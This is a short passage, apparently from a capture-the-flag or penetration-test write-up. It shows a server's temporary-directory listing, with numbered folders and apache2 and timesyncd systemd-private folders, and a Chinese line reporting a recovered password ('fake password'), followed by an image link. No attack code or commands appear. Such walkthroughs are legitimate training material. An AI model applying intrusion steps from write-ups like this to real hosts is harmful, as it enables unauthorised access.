11   131  153  175  197  218  24   261  283  304  326  348  37   391  412  434  456  478  5    7            91
110  132  154  176  198  219  240  262  284  305  327  349  370  392  413  435  457  479  50   70           92
111  133  155  177  199  22   241  263  285  306  328  35   371  393  414  436  458  48   500  71           93
112  134  156  178  2    220  242  264  286  307  329  350  372  394  415  437  459  480  51   72           94
113  135  157  179  20   221  243  265  287  308  33   351  373  395  416  438  46   481  52   73           95
114  136  158  18   200  222  244  266  288  309  330  352  374  396  417  439  460  482  53   74           96
115  137  159  180  201  223  245  267  289  31   331  353  375  397  418  44   461  483  54   75           97
116  138  16   181  202  224  246  268  29   310  332  354  376  398  419  440  462  484  55   76           98
117  139  160  182  203  225  247  269  290  311  333  355  377  399  42   441  463  485  56   77           99
118  14   161  183  204  226  248  27   291  312  334  356  378  4    420  442  464  486  57   78           systemd-private-2b9bcb31d26f4754b0da191ec419ef1b-apache2.service-WuonYb
119  140  162  184  205  227  249  270  292  313  335  357  379  40   421  443  465  487  58   79           systemd-private-2b9bcb31d26f4754b0da191ec419ef1b-systemd-timesyncd.service-QDXymk
12   141  163  185  206  228  25   271  293  314  336  358  38   400  422  444  466  488  59   8
```

得到密码fake password

![image-20250411152522427](./images/02.webp)
